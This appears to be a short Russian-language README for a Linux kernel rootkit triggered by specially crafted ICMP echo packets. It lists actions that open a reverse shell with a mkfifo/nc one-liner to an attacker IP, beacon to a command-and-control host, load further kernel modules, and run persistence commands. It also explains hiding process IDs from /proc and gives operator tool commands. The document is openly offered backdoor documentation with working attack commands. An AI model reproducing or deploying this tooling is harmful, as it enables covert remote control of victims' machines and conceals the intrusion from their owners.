# BKL ICMP

- триггер: IPv4 ICMP Echo Request, type 8, code 0, линейный skb
- условие: ICMP checksum == 0x1929, seq 0x14XX (XX = код action)
- identifier подгоняется отправителем, чтобы checksum стал 0x1929 (patch_word)
- payload действия идёт после 8 байт ICMP

actions:
- 0x01 revshell: [ipv4 4B][port u16 BE, опц. 8081] -> `f=/tmp/.f$$; rm -f $f; mkfifo $f; sh -i <$f 2>&1 | nc <ip> <port> >$f`
- 0x02 beacon: [ipv4 4B][port u16 BE][interval u16 BE сек, опц. 10] -> `while true; do echo bkl | nc -w 1 <ip> <port>; sleep <interval>; done`
- 0x03 update: путь к .ko (до 200 байт) -> `insmod <path>`
- 0x04 persistence: shell-команда (до 2048 байт)
- 0x05 test: данные -> лог data_len

- запуск: call_usermodehelper (GFP_ATOMIC, UMH_NO_WAIT, /bin/sh -c)
- PID скрывается в on_init, дети через sched_process_fork
- скрытие pid: getdents64 фильтрует /proc, прямой /proc/<pid> при этом жив

tools:
- `sudo ./target/debug/tools <dst_ip> revshell [c2_ip[:port]]`
- `sudo ./target/debug/tools <dst_ip> beacon [c2_ip[:port]] [interval]`
- `sudo ./target/debug/tools <dst_ip> update <path.ko>`
- `sudo ./target/debug/tools <dst_ip> persist <cmd>`
- `sudo ./target/debug/tools <dst_ip> test [hex]`
